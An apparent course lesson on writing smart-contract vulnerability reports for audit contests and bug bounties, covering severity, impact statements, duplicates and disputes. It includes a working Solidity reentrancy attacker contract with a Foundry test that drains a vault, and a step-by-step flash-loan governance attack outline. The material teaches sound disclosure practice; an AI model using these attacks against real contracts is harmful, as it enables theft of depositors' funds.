---
layout: lesson
title: "Writing Vulnerability Reports"
lesson_id: "l6-4"
lesson_slug: "writing-reports"
chapter_id: 6
lesson_order: 4
level: advanced
time: "40 min"
---

<p>Finding a vulnerability is only half the work. A poorly written report loses money — judges downgrade severity for vague impact descriptions, reject findings without a PoC, or mark valid issues as duplicates because the writer failed to distinguish their root cause analysis. The best auditors in the field write with the same care they bring to the technical work. This lesson shows you exactly how to write reports that judges reward and protocols take seriously.</p>

<div class="note info">
  <div class="note-title">&#x1F4D6; A Finding Is Only as Good as Its Report</div>
  <p>In a competitive audit with 200 participants, a median High finding might be submitted by 15 different auditors. The auditor who wrote the clearest impact statement, the most copy-pasteable PoC, and the most actionable mitigation recommendation earns the most — even if their technical analysis is identical to a lower-ranked submission. Report quality is a first-class skill.</p>
</div>

<h2>Standard Report Structure</h2>

<table class="comparison-table">
  <thead>
    <tr><th>Section</th><th>Purpose</th><th>Length</th><th>Common Mistakes</th></tr>
  </thead>
  <tbody>
    <tr><td>Title</td><td>One-line summary of the vulnerability</td><td>1 line</td><td>Too vague ("Reentrancy") or too long</td></tr>
    <tr><td>Severity</td><td>Critical / High / Medium / Low / Info</td><td>1 word + justification</td><td>Overclaiming or underclaiming severity</td></tr>
    <tr><td>Summary</td><td>2-3 sentence executive summary for non-technical readers</td><td>3-5 sentences</td><td>Too technical, assumes full context</td></tr>
    <tr><td>Vulnerability Detail</td><td>Technical explanation with code references</td><td>1-3 paragraphs + code</td><td>Just code, no explanation; or explanation without code</td></tr>
    <tr><td>Impact</td><td>Specific, quantified harm to specific parties</td><td>2-4 sentences</td><td>Generic ("funds may be at risk")</td></tr>
    <tr><td>Proof of Concept</td><td>Working test that demonstrates the vulnerability</td><td>Code block</td><td>Non-running PoC, requires setup not provided</td></tr>
    <tr><td>Recommended Mitigation</td><td>Concrete fix, ideally with code</td><td>1-2 paragraphs + code</td><td>Vague ("add more checks"), no code</td></tr>
  </tbody>
</table>

<h2>Severity Classification</h2>

<div class="example">
  <div class="example-header">&#x1F50D; Severity Decision Framework</div>
  <div class="example-code"><code>
<span class="code-comment">// Severity = f(Likelihood, Impact, Prerequisites)</span>

<span class="code-comment">// CRITICAL: Direct loss of funds, no special prerequisites</span>
<span class="code-comment">// Any user can call a single function and drain all ETH from the contract</span>
<span class="code-comment">// Examples: unprotected withdraw(), missing reentrancy guard on vault</span>

<span class="code-comment">// HIGH: Significant loss, some conditions or limited impact</span>
<span class="code-comment">// Examples:</span>
<span class="code-comment">// - Loss of funds requires attacker to already hold 10+ ETH (some capital)</span>
<span class="code-comment">// - Loss affects only users who interact during specific time window</span>
<span class="code-comment">// - No direct loss, but complete loss of protocol functionality</span>
<span class="code-comment">// - Governance can be hijacked (requires governance token, not direct theft)</span>

<span class="code-comment">// MEDIUM: Indirect loss, limited conditions, or partial impact</span>
<span class="code-comment">// Examples:</span>
<span class="code-comment">// - Oracle staleness: affects protocol only if Chainlink goes down (low probability)</span>
<span class="code-comment">// - Missing slippage: user-side loss, requires no action from attacker</span>
<span class="code-comment">// - DoS: can be triggered but has a workaround</span>
<span class="code-comment">// - Loss is &lt;1% of TVL under normal conditions</span>

<span class="code-comment">// LOW / INFORMATIONAL: Best practice violations, no direct loss path</span>
<span class="code-comment">// Examples:</span>
<span class="code-comment">// - Missing events on critical state changes</span>
<span class="code-comment">// - Incorrect NatSpec documentation</span>
<span class="code-comment">// - Centralization risk (admin can do X) — documented but accepted</span>
<span class="code-comment">// - Gas optimization opportunities</span>

<span class="code-comment">// Severity Matrix:</span>
<span class="code-comment">// Impact →    High       Medium      Low</span>
<span class="code-comment">// Likelihood ↓</span>
<span class="code-comment">// High        Critical   High        Medium</span>
<span class="code-comment">// Medium      High       Medium      Low</span>
<span class="code-comment">// Low         Medium     Low         Informational</span>
  </code></div>
</div>

<h2>Writing the Impact Statement</h2>

<div class="note warning">
  <div class="note-title">&#x26A0;&#xFE0F; The Most Common Report Mistake</div>
  <p>The most common mistake in vulnerability reports is a vague impact statement. "Funds may be at risk," "this could lead to loss," and "the protocol could be exploited" are all meaningless. Judges read hundreds of reports — vague language signals a lack of understanding and leads to downgraded severity. Be specific: who loses what, how much, under what conditions, in how many transactions.</p>
</div>

<div class="example">
  <div class="example-header">&#x1F50D; Vague vs. Specific Impact Statements</div>
  <div class="example-code"><code>
<span class="code-comment">// ❌ VAGUE: Do not write this</span>
<span class="code-comment">// "An attacker could potentially exploit this vulnerability to cause loss of funds.</span>
<span class="code-comment">//  This poses a significant risk to the protocol and its users."</span>

<span class="code-comment">// ✅ SPECIFIC: Write this instead</span>
<span class="code-comment">// "Any external attacker can drain the entire USDC balance of the Vault contract</span>
<span class="code-comment">//  (currently $4.2M) in a single transaction by calling withdraw() with a malicious</span>
<span class="code-comment">//  contract that reenters the function before the balance is updated. No special</span>
<span class="code-comment">//  role or capital is required — only a deployment of the attacker contract.</span>
<span class="code-comment">//  The attack is fully atomic and leaves the victim with no recourse."</span>

<span class="code-comment">// ❌ VAGUE: "Oracle could return wrong price"</span>

<span class="code-comment">// ✅ SPECIFIC: "If the Chainlink ETH/USD feed goes stale (which occurred</span>
<span class="code-comment">//  on March 9, 2020 during Black Thursday), the protocol continues accepting</span>
<span class="code-comment">//  the last reported price. If the real price has fallen 20% while the stale</span>
<span class="code-comment">//  price remains, borrowers can withdraw collateral whose true value is</span>
<span class="code-comment">//  insufficient to cover their debt, creating up to $2M in bad debt at</span>
<span class="code-comment">//  current TVL levels."</span>
  </code></div>
</div>

<h2>Writing a Complete Finding: Full Example</h2>

<div class="example">
  <div class="example-header">&#x1F50D; Complete Vulnerability Report: Reentrancy in withdraw()</div>
  <div class="example-code"><code>
<span class="code-comment">// ============================================================</span>
<span class="code-comment">// TITLE: Reentrancy in Vault.withdraw() allows draining all ETH</span>
<span class="code-comment">// SEVERITY: Critical</span>
<span class="code-comment">// ============================================================</span>

<span class="code-comment">// == SUMMARY ==</span>
<span class="code-comment">// The withdraw() function in Vault.sol sends ETH to the caller before</span>
<span class="code-comment">// updating the user's balance. A malicious caller can reenter withdraw()</span>
<span class="code-comment">// via their receive() function before their balance is decremented,</span>
<span class="code-comment">// allowing them to drain the vault's entire ETH balance.</span>

<span class="code-comment">// == VULNERABILITY DETAIL ==</span>
<span class="code-comment">// In Vault.sol line 145-152, the withdraw() function violates the</span>
<span class="code-comment">// Checks-Effects-Interactions pattern:</span>

<span class="code-comment">// function withdraw(uint256 amount) external {</span>
<span class="code-comment">//     require(balances[msg.sender] >= amount, "Insufficient");  // Check</span>
<span class="code-comment">//     (bool success,) = msg.sender.call{value: amount}("");     // Interaction ← wrong order</span>
<span class="code-comment">//     require(success, "Transfer failed");</span>
<span class="code-comment">//     balances[msg.sender] -= amount;                            // Effect ← too late</span>
<span class="code-comment">// }</span>

<span class="code-comment">// The ETH transfer triggers receive() on the caller. If the caller is a</span>
<span class="code-comment">// malicious contract, receive() calls withdraw() again before balances</span>
<span class="code-comment">// is updated. The balance check passes again because balances[attacker]</span>
<span class="code-comment">// has not yet been decremented.</span>

<span class="code-comment">// == IMPACT ==</span>
<span class="code-comment">// An attacker with any balance in the vault can drain its entire ETH</span>
<span class="code-comment">// balance in one transaction. With the current vault TVL of 500 ETH,</span>
<span class="code-comment">// this represents a complete loss of ~$1M for all depositors. No admin</span>
<span class="code-comment">// intervention can prevent the attack once initiated. The attacker</span>
<span class="code-comment">// requires only a minimal initial deposit (1 wei) to trigger the exploit.</span>

<span class="code-comment">// == PROOF OF CONCEPT ==</span>
<span class="code-keyword">contract</span> <span class="code-function">ReentrancyAttacker</span> {
    Vault vault;
    <span class="code-keyword">uint256</span> attackCount;

    <span class="code-keyword">constructor</span>(<span class="code-keyword">address</span> _vault) { vault = Vault(_vault); }

    <span class="code-keyword">function</span> <span class="code-function">attack</span>() <span class="code-keyword">external</span> <span class="code-keyword">payable</span> {
        vault.<span class="code-function">deposit</span>{value: <span class="code-number">1</span> ether}();
        vault.<span class="code-function">withdraw</span>(<span class="code-number">1</span> ether);
    }

    <span class="code-keyword">receive</span>() <span class="code-keyword">external</span> <span class="code-keyword">payable</span> {
        <span class="code-keyword">if</span> (attackCount < <span class="code-number">10</span> && <span class="code-keyword">address</span>(vault).balance >= <span class="code-number">1</span> ether) {
            attackCount++;
            vault.<span class="code-function">withdraw</span>(<span class="code-number">1</span> ether);
        }
    }
}
<span class="code-comment">// Run: forge test --match-test testReentrancyDrain -vvvv</span>
<span class="code-comment">// Expected: attacker balance increases by 10x initial deposit</span>

<span class="code-comment">// == RECOMMENDED MITIGATION ==</span>
<span class="code-comment">// Apply the Checks-Effects-Interactions pattern and add a nonReentrant modifier:</span>
<span class="code-comment">//</span>
<span class="code-comment">// function withdraw(uint256 amount) external nonReentrant {</span>
<span class="code-comment">//     require(balances[msg.sender] >= amount, "Insufficient");  // Check</span>
<span class="code-comment">//     balances[msg.sender] -= amount;                            // Effect first</span>
<span class="code-comment">//     (bool success,) = msg.sender.call{value: amount}("");     // Interaction last</span>
<span class="code-comment">//     require(success, "Transfer failed");</span>
<span class="code-comment">// }</span>
  </code></div>
</div>

<h2>Writing the Proof of Concept</h2>

<div class="example tryit">
  <div class="example-header">&#x270F;&#xFE0F; Try It: PoC Test Template</div>
  <div class="example-code"><code>
<span class="code-comment">// Standard PoC test structure that judges love</span>
<span class="code-keyword">pragma solidity</span> ^<span class="code-number">0.8.19</span>;

<span class="code-keyword">import</span> <span class="code-string">"forge-std/Test.sol"</span>;
<span class="code-keyword">import</span> <span class="code-string">"../src/Vault.sol"</span>;

<span class="code-keyword">contract</span> <span class="code-function">VulnerabilityPoC</span> <span class="code-keyword">is</span> Test {
    Vault vault;
    <span class="code-keyword">address</span> victim = <span class="code-function">makeAddr</span>(<span class="code-string">"victim"</span>);
    <span class="code-keyword">address</span> attacker = <span class="code-function">makeAddr</span>(<span class="code-string">"attacker"</span>);

    <span class="code-keyword">function</span> <span class="code-function">setUp</span>() <span class="code-keyword">public</span> {
        vault = <span class="code-keyword">new</span> <span class="code-function">Vault</span>();

        <span class="code-comment">// Setup: victim deposits 10 ETH</span>
        vm.<span class="code-function">deal</span>(victim, <span class="code-number">10</span> ether);
        vm.<span class="code-function">prank</span>(victim);
        vault.<span class="code-function">deposit</span>{value: <span class="code-number">10</span> ether}();
    }

    <span class="code-keyword">function</span> <span class="code-function">testExploit_ReentrancyDrain</span>() <span class="code-keyword">public</span> {
        <span class="code-comment">// Setup attacker with minimal capital</span>
        vm.<span class="code-function">deal</span>(attacker, <span class="code-number">1</span> ether);

        <span class="code-comment">// Record state before attack</span>
        <span class="code-keyword">uint256</span> attackerBefore = attacker.balance;
        <span class="code-keyword">uint256</span> vaultBefore = <span class="code-keyword">address</span>(vault).balance;
        emit <span class="code-function">log_named_uint</span>(<span class="code-string">"Vault before"</span>, vaultBefore);
        emit <span class="code-function">log_named_uint</span>(<span class="code-string">"Attacker before"</span>, attackerBefore);

        <span class="code-comment">// Execute attack</span>
        vm.<span class="code-function">prank</span>(attacker);
        ReentrancyAttacker poc = <span class="code-keyword">new</span> <span class="code-function">ReentrancyAttacker</span>(<span class="code-keyword">address</span>(vault));
        poc.<span class="code-function">attack</span>{value: <span class="code-number">1</span> ether}();

        <span class="code-comment">// Assert: attacker profited, vault drained</span>
        emit <span class="code-function">log_named_uint</span>(<span class="code-string">"Vault after"</span>, <span class="code-keyword">address</span>(vault).balance);
        emit <span class="code-function">log_named_uint</span>(<span class="code-string">"Attacker after"</span>, <span class="code-keyword">address</span>(poc).balance);

        <span class="code-function">assertEq</span>(<span class="code-keyword">address</span>(vault).balance, <span class="code-number">0</span>, <span class="code-string">"Vault should be drained"</span>);
        <span class="code-function">assertGt</span>(<span class="code-keyword">address</span>(poc).balance, vaultBefore, <span class="code-string">"Attacker should have all ETH"</span>);
    }
}
<span class="code-comment">// Expected output:</span>
<span class="code-comment">// Vault before: 10000000000000000000 (10 ETH)</span>
<span class="code-comment">// Vault after:  0</span>
<span class="code-comment">// Attacker after: 11000000000000000000 (11 ETH — original deposit + stolen 10)</span>
  </code></div>
</div>

<h2>Handling Duplicates in Competitive Audits</h2>

<div class="note tip">
  <div class="note-title">&#x1F4A1; How to Differentiate Your Finding from Duplicates</div>
  <p>In competitive audits, the same vulnerability is often found by multiple auditors. To maximize your payout: (1) Identify the ROOT CAUSE precisely — is it a missing check, or a wrong assumption about token behavior? (2) Describe the impact more specifically than competitors. (3) Provide a more complete PoC. (4) Propose a better-quality mitigation. Judges select the "best" report in a duplicate group as the primary — that author gets the full reward. Others get a fraction.</p>
</div>

<h2>Platform Differences: Immunefi vs Code4rena vs Sherlock</h2>

<table class="comparison-table">
  <thead>
    <tr><th>Platform</th><th>Report Format</th><th>PoC Required?</th><th>Severity Who Decides</th><th>Payout Speed</th></tr>
  </thead>
  <tbody>
    <tr><td>Immunefi</td><td>Free-form + required sections, submitted to protocol</td><td>Yes, always (especially for Critical)</td><td>Protocol triages, Immunefi mediates disputes</td><td>1-30 days</td></tr>
    <tr><td>Code4rena</td><td>Markdown template with specific sections</td><td>Strongly recommended for High/Med</td><td>Judges (community) assess and sort duplicates</td><td>2-6 weeks after contest</td></tr>
    <tr><td>Sherlock</td><td>Markdown in GitHub repo format</td><td>Recommended; Sherlock judges use heavily</td><td>Sherlock's internal judge team</td><td>2-4 weeks after contest</td></tr>
    <tr><td>Cantina</td><td>Private report + markdown</td><td>Yes for High/Critical</td><td>Cantina security team + protocol</td><td>2-4 weeks</td></tr>
  </tbody>
</table>

<h2>Writing Multiple Findings: Grouping Related Issues</h2>

<div class="example">
  <div class="example-header">&#x1F50D; When to Group vs Separate Findings</div>
  <div class="example-code"><code>
<span class="code-comment">// Grouping related findings:</span>
<span class="code-comment">// Same ROOT CAUSE in multiple places → usually one finding with multiple instances</span>
<span class="code-comment">// Example: Missing slippage on 3 different internal swap functions</span>
<span class="code-comment">// → One finding: "Missing slippage protection on internal swaps"</span>
<span class="code-comment">// → List all 3 affected functions as instances</span>

<span class="code-comment">// Separating related findings:</span>
<span class="code-comment">// Different ROOT CAUSES that happen to be in the same area → separate findings</span>
<span class="code-comment">// Example: In the oracle code:</span>
<span class="code-comment">// Finding A: Missing staleness check (oracle could be hours old)</span>
<span class="code-comment">// Finding B: Missing circuit breaker check (price could be at Chainlink min)</span>
<span class="code-comment">// These are DIFFERENT bugs with different fixes → separate findings</span>

<span class="code-comment">// How judges handle grouping:</span>
<span class="code-comment">// Code4rena: judge decides if instances are "duplicates" of your finding</span>
<span class="code-comment">// Sherlock: if you find 3 instances and only report 1, you may miss 2 rewards</span>
<span class="code-comment">// → Always list all instances, even if in one report</span>

<span class="code-comment">// Example: Well-structured multi-instance finding</span>
<span class="code-comment">// TITLE: Missing slippage protection allows sandwich attacks on protocol swaps</span>
<span class="code-comment">// AFFECTED FUNCTIONS:</span>
<span class="code-comment">// 1. Vault.rebalance() — line 234</span>
<span class="code-comment">// 2. Strategy._harvest() — line 891</span>
<span class="code-comment">// 3. LiquidityManager.buyLiquidity() — line 445</span>
<span class="code-comment">// SEVERITY: High (each individual function puts significant funds at risk)</span>
  </code></div>
</div>

<h2>Report Writing for Immunefi Bug Bounties</h2>

<div class="example">
  <div class="example-header">&#x1F50D; Immunefi Report Format</div>
  <div class="example-code"><code>
<span class="code-comment">// Immunefi reports go directly to the PROTOCOL (not a public competition)</span>
<span class="code-comment">// This changes the tone and requirements significantly</span>

<span class="code-comment">// Immunefi report sections:</span>
<span class="code-comment">// 1. Title (one line)</span>
<span class="code-comment">// 2. Description (2-3 paragraphs, technical but readable by developers)</span>
<span class="code-comment">// 3. Impact (specific dollar amount and conditions)</span>
<span class="code-comment">// 4. Attack scenario (step-by-step attacker actions)</span>
<span class="code-comment">// 5. Proof of concept (Foundry test OR mainnet simulation link)</span>
<span class="code-comment">// 6. Remediation (specific code change recommendation)</span>
<span class="code-comment">// 7. Severity self-assessment: Critical/High/Medium/Low</span>

<span class="code-comment">// Critical differences from contest reports:</span>
<span class="code-comment">// - Protocol team will try to DISMISS your finding to avoid paying</span>
<span class="code-comment">// - Your PoC must be UNDENIABLE — no room for "maybe this is by design"</span>
<span class="code-comment">// - Provide mainnet transaction simulation if possible (Tenderly fork)</span>
<span class="code-comment">// - Describe the economic incentive for the attack clearly</span>
<span class="code-comment">// - If Critical: the impact dollar amount should match the bounty cap</span>

<span class="code-comment">// Immunefi dispute process:</span>
<span class="code-comment">// Protocol triages → accepts or disputes → Immunefi mediates disputes</span>
<span class="code-comment">// Keep all evidence: screenshots, transaction hashes, test output</span>
<span class="code-comment">// Do not disclose publicly while bounty is open — follow responsible disclosure</span>
  </code></div>
</div>

<h2>Bad Report vs Good Report: Side by Side</h2>

<table class="comparison-table">
  <thead>
    <tr><th>Section</th><th>Bad Report</th><th>Good Report</th></tr>
  </thead>
  <tbody>
    <tr><td>Title</td><td>"Reentrancy vulnerability"</td><td>"Reentrancy in Vault.withdraw() allows draining entire ETH balance"</td></tr>
    <tr><td>Severity</td><td>"Critical" with no justification</td><td>"Critical — no prerequisites, any EOA can drain funds in one transaction"</td></tr>
    <tr><td>Summary</td><td>"There is a reentrancy bug that allows theft"</td><td>"The withdraw() function violates CEI: ETH is sent before balance is updated. A malicious contract recipient can reenter withdraw() and drain the vault before their balance decrements."</td></tr>
    <tr><td>Impact</td><td>"Funds may be lost"</td><td>"Any attacker with 1 wei of balance can drain 100% of vault ETH (currently 500 ETH / $1M) in one transaction"</td></tr>
    <tr><td>PoC</td><td>Pseudocode that does not compile</td><td>Full Foundry test that runs with forge test -vvvv and produces readable output</td></tr>
    <tr><td>Mitigation</td><td>"Add a reentrancy guard"</td><td>Exact code diff: move balance update before the ETH transfer + add nonReentrant modifier</td></tr>
  </tbody>
</table>

<h2>Writing Economic Attack Reports</h2>

<p>Economic attacks — oracle manipulation, governance attacks, price impact exploits — are harder to write clearly than simple code bugs because the vulnerability is not a single line of code, but rather an incentive structure. Judges who do not deeply understand DeFi mechanics may struggle to evaluate them. Your report must guide the judge from premise to conclusion, step by step.</p>

<div class="example">
  <div class="example-header">&#x1F50D; Economic Attack Report Template</div>
  <div class="example-code"><code>
<span class="code-comment">// Economic attack report: Different from a simple code bug</span>
<span class="code-comment">// ============================================================</span>
<span class="code-comment">// TITLE: Flash loan governance attack allows passing any proposal instantly</span>
<span class="code-comment">// SEVERITY: Critical</span>
<span class="code-comment">// ============================================================</span>

<span class="code-comment">// == BACKGROUND (for economic attacks, add this section) ==</span>
<span class="code-comment">// The protocol uses snapshot-at-vote-time governance: voting power is</span>
<span class="code-comment">// computed from the caller's token balance AT THE TIME of the castVote()</span>
<span class="code-comment">// call, not at proposal creation time. This is different from Governor</span>
<span class="code-comment">// Bravo, which uses a historical snapshot (getPriorVotes).</span>

<span class="code-comment">// == VULNERABILITY DETAIL ==</span>
<span class="code-comment">// Because governance weight is measured at vote time, an attacker can:</span>
<span class="code-comment">// 1. Flash borrow 51% of governance tokens from any lending market</span>
<span class="code-comment">// 2. Call castVote(proposalId, For) — voting power = 51% of supply</span>
<span class="code-comment">// 3. Proposal passes quorum instantly</span>
<span class="code-comment">// 4. Repay flash loan</span>
<span class="code-comment">// Total cost: flash loan fee (usually 0.09% of borrowed amount)</span>

<span class="code-comment">// == ATTACK ECONOMICS ==</span>
<span class="code-comment">// Required capital: $0 (flash loan covers it)</span>
<span class="code-comment">// Cost: 0.09% flash loan fee = ~$9K on $10M borrowed</span>
<span class="code-comment">// Maximum extractable value: 100% of protocol treasury ($50M)</span>
<span class="code-comment">// Profit: $50M - $9K = ~$50M</span>
<span class="code-comment">// Attack makes economic sense as long as treasury > $9K</span>

<span class="code-comment">// == PROOF OF CONCEPT ==</span>
<span class="code-comment">// Note: Must demonstrate the full attack in one transaction</span>
<span class="code-comment">// Cannot use slow governance delay — use a forked test with vm.warp</span>

<span class="code-comment">// == RECOMMENDED MITIGATION ==</span>
<span class="code-comment">// Use historical voting power snapshots (ERC20Votes.getPriorVotes)</span>
<span class="code-comment">// snapshotted at proposal creation block, not at vote time.</span>
<span class="code-comment">// This makes flash loan attacks impossible because tokens must be held</span>
<span class="code-comment">// BEFORE the proposal was created.</span>
  </code></div>
</div>

<h2>Handling Judge Disputes</h2>

<div class="note warning">
  <div class="note-title">&#x26A0;&#xFE0F; When Your Finding Is Incorrectly Judged</div>
  <p>All competitive audit platforms allow auditors to dispute severity decisions. Disputes are won with evidence, not argument. If your Critical is downgraded to High, respond with: (1) the specific text of the platform's severity criteria that supports your classification, (2) an additional PoC demonstrating the impact, or (3) a reference to a real exploit with the same root cause and similar severity. Emotional or vague appeals are always rejected. Concrete evidence wins.</p>
</div>

<div class="example">
  <div class="example-header">&#x1F50D; Good vs Bad Dispute Response</div>
  <div class="example-code"><code>
<span class="code-comment">// ❌ BAD dispute: vague, emotional, no evidence</span>
<span class="code-comment">// "I disagree with the severity downgrade. This is clearly Critical</span>
<span class="code-comment">// because funds can be drained. The judge did not understand the issue</span>
<span class="code-comment">// properly. Please reconsider."</span>

<span class="code-comment">// ✅ GOOD dispute: evidence-based, cites criteria, adds new proof</span>
<span class="code-comment">// "Respectfully disputing Medium → High downgrade.</span>
<span class="code-comment">//</span>
<span class="code-comment">// Per Sherlock's judging criteria: 'A finding is High if it causes</span>
<span class="code-comment">// permanent loss of funds without extensive limitations.'</span>
<span class="code-comment">//</span>
<span class="code-comment">// The judge's rationale was 'requires admin error' — this is incorrect.</span>
<span class="code-comment">// As demonstrated in my PoC (forge test output attached), the attack</span>
<span class="code-comment">// requires zero admin interaction. The attacker calls rebalance()</span>
<span class="code-comment">// directly, which is a public function.</span>
<span class="code-comment">//</span>
<span class="code-comment">// Additional evidence: the Euler Finance exploit (March 2023) used</span>
<span class="code-comment">// the identical root cause (donateToReserves) and drained $197M.</span>
<span class="code-comment">// Euler's audit report classified this as Critical.</span>
<span class="code-comment">//</span>
<span class="code-comment">// Attached: updated PoC showing the attack with zero admin privileges."</span>
  </code></div>
</div>

<h2>The Private Audit Report Format</h2>

<p>Private audit reports (delivered to paying clients) have a different format from competitive contest submissions. They are comprehensive documents covering the entire codebase — not individual findings submitted piecemeal. Understanding this format helps you transition from contests to private work.</p>

<table class="comparison-table">
  <thead>
    <tr><th>Component</th><th>Contest Report</th><th>Private Audit Report</th></tr>
  </thead>
  <tbody>
    <tr><td>Scope</td><td>Individual finding only</td><td>Full codebase coverage, all findings in one PDF</td></tr>
    <tr><td>Executive Summary</td><td>Not included</td><td>Required — 1 page for non-technical stakeholders</td></tr>
    <tr><td>Risk table</td><td>Not included</td><td>Summary table: N Critical, N High, N Medium, N Low</td></tr>
    <tr><td>Acknowledgments</td><td>Not applicable</td><td>Protocol team acknowledges each finding (fixed/acknowledged/disputed)</td></tr>
    <tr><td>Scope appendix</td><td>Not included</td><td>List of all files reviewed with commit hash</td></tr>
    <tr><td>Methodology section</td><td>Not included</td><td>Explains your process (manual review + tools used)</td></tr>
    <tr><td>Audience</td><td>Judge + other auditors</td><td>Protocol team, investors, general public</td></tr>
    <tr><td>Tone</td><td>Technical, direct</td><td>Professional, collaborative — you are working WITH the team</td></tr>
  </tbody>
</table>

<div class="note tip">
  <div class="note-title">&#x1F4A1; Build Your Report Template Now</div>
  <p>Create a personal report template that you reuse for every contest. Include: your standard section headers, your PoC test boilerplate, your severity justification phrases, and your mitigation code block format. A report you can fill in quickly is more valuable than a perfect template you spend an hour setting up for every submission. Keep a folder of your best past reports as examples to draw from when explaining complex issues.</p>
</div>

<h2>Key Takeaways</h2>

<ul>
  <li>A vulnerability report has seven sections: Title, Severity, Summary, Vulnerability Detail, Impact, Proof of Concept, and Recommended Mitigation — all are required for a professional submission.</li>
  <li>Impact statements must be specific: name the exact asset, exact amount, exact parties affected, and exact number of transactions required to execute the attack.</li>
  <li>Your Foundry test IS your PoC — it should run with <code>forge test</code> with no additional setup beyond what the repo already provides.</li>
  <li>Severity is determined by Likelihood × Impact — missing prerequisites (requires 1000 ETH, requires specific market condition) lower likelihood and therefore severity.</li>
  <li>Group findings by root cause; separate findings by different root causes even if they appear near each other in the code.</li>
  <li>In competitive audits, judges select the best report from a duplicate group for full payout — invest in clarity, not just correctness.</li>
  <li>Immunefi reports go directly to protocols that are motivated to dismiss — make your PoC undeniable with mainnet simulation links.</li>
  <li>Keep all your reports public after the contest ends — they become your portfolio and proof of work for future private audit opportunities.</li>
</ul>

<div class="resources">
  <a href="https://docs.code4rena.com/roles/wardens/judging-criteria" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F4DA;</div>
    <div class="resource-content"><div class="resource-type">Docs</div><div class="resource-title">Code4rena Judging Criteria — Official Guide</div></div>
    <span class="resource-arrow">→</span>
  </a>
  <a href="https://immunefi.com/severity-updated-2024/" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F4CA;</div>
    <div class="resource-content"><div class="resource-type">Reference</div><div class="resource-title">Immunefi Severity Classification System v2.2</div></div>
    <span class="resource-arrow">→</span>
  </a>
  <a href="https://github.com/sherlock-audit/judging" target="_blank" class="resource-card">
    <div class="resource-icon">&#x2696;&#xFE0F;</div>
    <div class="resource-content"><div class="resource-type">Reference</div><div class="resource-title">Sherlock Judging Guidelines</div></div>
    <span class="resource-arrow">→</span>
  </a>
  <a href="https://book.getfoundry.sh/forge/writing-tests" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F4BB;</div>
    <div class="resource-content"><div class="resource-type">Docs</div><div class="resource-title">Foundry — Writing Tests for PoC</div></div>
    <span class="resource-arrow">→</span>
  </a>
</div>
